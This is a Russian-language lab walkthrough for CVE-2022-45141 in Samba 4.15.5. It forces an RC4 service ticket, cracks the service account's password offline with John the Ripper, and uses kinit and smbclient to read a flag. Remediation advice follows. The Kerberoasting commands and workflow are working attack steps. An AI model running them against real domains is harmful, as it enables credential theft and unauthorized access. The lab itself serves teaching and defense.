# CVE-2022-45141: RC4-downgrade и офлайн-подбор

`svcflag` имеет SPN `HTTP/flag.lab.test` и `msDS-SupportedEncryptionTypes=24` — AES128 + AES256 без RC4. Уязвимый Heimdal-built Samba 4.15.5 всё равно выдаёт RC4-HMAC service ticket.

Полученный билет позволяет проверять пароли офлайн. Для наглядности используется слабый пароль `Summer2022!` и словарь из четырёх слов.

## Автоматический запуск

```bash
python lab.py attack 2
```

Сценарий выполняет:

1. Прямой AS-запрос и получение обычного TGT `student`.
2. TGS-запрос `HTTP/flag.lab.test` с RC4-preferred списком типов шифрования. LDAP не используется.
3. Проверку `$krb5tgs$23$` и сохранение хеша в `.artifacts/roast.txt`.
4. Подбор пароля John Jumbo на CPU и проверку результата по новому pot-файлу.
5. `kinit` для `svcflag` и чтение второго флага через Kerberos SMB.

Используется Impacket из закреплённого коммита `04de177a`: выпуски без исправления TGS-authenticator checksum не совместимы с этим Samba/Heimdal KDC.

## Ручной запуск

1. Получить service ticket и сформировать хеш:

   ```bash
   docker compose run --rm -T attacker-roast \
     python /opt/lab/scenarios/02-rc4-downgrade/roast.py
   ```

   Файл `.artifacts/roast.txt` должен начинаться с `$krb5tgs$23$`. Сам PoC короткий: `getKerberosTGT` → `getKerberosTGS` → разбор `TGS_REP`.

2. Подобрать пароль:

   ```bash
   docker compose run --rm -T john best \
     --format=krb5tgs \
     --wordlist=/scenario/wordlist.txt \
     --pot=/work/john.pot \
     /work/roast.txt
   ```

3. Аутентифицироваться как `svcflag` и прочитать флаг:

   ```bash
   python lab.py shell 2
   printf '%s\n' "$SVC_PASSWORD" | kinit "$SVC_PRINCIPAL"
   smbclient //dc1.lab.test/protected \
     --use-kerberos=required \
     --use-krb5-ccache=/artifacts/svcflag.ccache \
     -c 'get flag.txt -'
   ```

Ожидаемый и подтверждённый при запуске флаг:

```text
FLAG{cve45141_second_flag}
```

## После обновления

`python lab.py verify-fixed` запрашивает только AES и ожидает service ticket `$krb5tgs$18$`; допустим также AES128 `$krb5tgs$17$`. John по-прежнему находит слабый пароль: CVE исправлена, а небезопасная конфигурация осталась.

Поэтому кроме обновления нужны стойкий уникальный пароль или gMSA там, где применимо, минимальные привилегии и удаление ненужных SPN. Сама настройка `msDS-SupportedEncryptionTypes=24` не является workaround для уязвимой версии.

Источник: [описание Samba](https://www.samba.org/samba/security/CVE-2022-45141.html).
